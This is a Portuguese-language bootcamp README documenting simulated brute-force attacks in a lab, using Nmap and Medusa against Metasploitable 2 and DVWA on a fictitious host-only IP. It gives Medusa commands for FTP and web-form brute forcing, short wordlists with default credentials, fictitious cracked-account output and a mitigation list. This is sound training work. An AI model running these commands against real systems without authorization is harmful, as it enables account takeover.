# 🛡️Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Este repositório documenta minha experiência prática e teórica durante a etapa do bootcamp de Cibersegurança do Santander + DIO, cujo objetivo é aplicar ataques de força bruta utilizando Kali Linux, Medusa e ambientes vulneráveis como Metasploitable 2 e DVWA.

Devido a problemas técnicos com minha máquina virtual Metasploitable 2, especificamente, a impossibilidade de identificar o IP da VM utilizando o comando `ip a`,  não foi possível realizar a etapa prática completa conforme demonstrado em vídeo pela instrutora. Apesar disso, compreendi os conceitos, ferramentas, comandos e fluxos utilizados, os quais descrevo  aqui, incluindo exemplos simulados e fictícios de ataques de força bruta para demonstrar entendimento.

## 📌 Objetivos do Projeto

- Entender como funcionam ataques de força bruta em diferentes protocolos (FTP, Web/DVWA e SMB);

- Utilizar ferramentas como Nmap e Medusa para auditoria ofensiva;
- Documentar todo o processo técnico e reflexões;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Utilizar o GitHub como portfólio técnico.

## ⚙️ 1. Configuração do Ambiente

- Kali Linux – máquina atacante
Metasploitable 2 – máquina vulnerável (alvo)
- Rede: Host-Only no VirtualBox
  - Observação: A máquina Metasploitable 2 apresentou erro na exibição de interfaces, impossibilitando obter o IP pelo comando `ip a`, o que inviabilizou testes reais. Para fins didáticos, o IP fictício 192.168.56.102 será utilizado nos exemplos.

## 🔍 2. Reconhecimento com Nmap

Antes de iniciar um ataque, é necessário mapear portas e serviços expostos pelo alvo.

**Exemplo de comando utilizado pela instrutora (simulado):**

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.102
```

 **Resultado (fictício):**

| PORTA    | ESTADO | SERVIÇO |
| -------- | ------ | ---------------- |
| 21/tcp   | open   | ftp              |
| 22/tcp   | open   | ssh              |
| 80/tcp   | open   | http             |
| 139/tcp  | open   | netbios-ssn      |
| 445/tcp  | open   | netbios-ssn      |


## 🔐 3. Ataques Simulados de Força Bruta

### 3.1. Ataque de força bruta em FTP (Medusa)

**Comando utilizado (simulado)**

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

**Explicação das flags:**

| FLAG | FUNÇÃO | 
| -----| --------------------- | 
| -h   | host alvo             | 
| -U   | lista de usuários     |   
| -P   | lista de senhas       |  
| -M   | módulo (FTP)          | 
| -t   | threads simultâneas   | 


**Exemplo de wordlist (arquivo simples):**

```bash
123456
admin
msfadmin
password
toor
```

**Possível saída fictícia:**

```bash
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin
```

**Isso demonstra como o Medusa identifica combinações válidas durante o ataque.**

### 3.2. Força bruta em formulário web – DVWA (simulado)

**Como o DVWA roda via HTTP, seria utilizado o módulo http-form.**

**Comando simulado:**

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http-form \
  -m PAGE:"/dvwa/login.php" \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m "FAIL-Login failed" -t 6
```

**Exemplo de lista de usuários:**

```bash
msfadmin
guest
test
```

Possível resultado fictício:
ACCOUNT FOUND: [http-form] User: msfadmin Password: password

## 📝 4. Wordlists Criadas

**Como parte do desafio, criei wordlists simples para testar:**

**users.txt**
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

**pass.txt**
```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

## 🧠 5. O que Aprendi

-  Como identificar portas expostas com Nmap
-  Como funcionam ataques de força bruta
-  Diferença entre brute force, dictionary attack e password spraying
-  Como usar o Medusa com módulos diferentes (FTP, HTTP, SMB)
-  Importância das wordlists
-  Riscos associados à falta de políticas de senha


#
Mesmo sem realizar os testes completos, consegui compreender cada etapa da explicação da instrutora.


## 🛡️ 6. Medidas de Mitigação

**Durante o aprendizado, entendi que ataques desse tipo podem ser prevenidos através de:**

-  Políticas de senhas fortes
-  Bloqueio de tentativas falhas (fail2ban)
-  Captcha em formulários
-  Autenticação multifator (MFA)
-  Desativação de serviços desnecessários
-  Limitação de IPs ou geolocalização
-  Logging e monitoramento contínuo
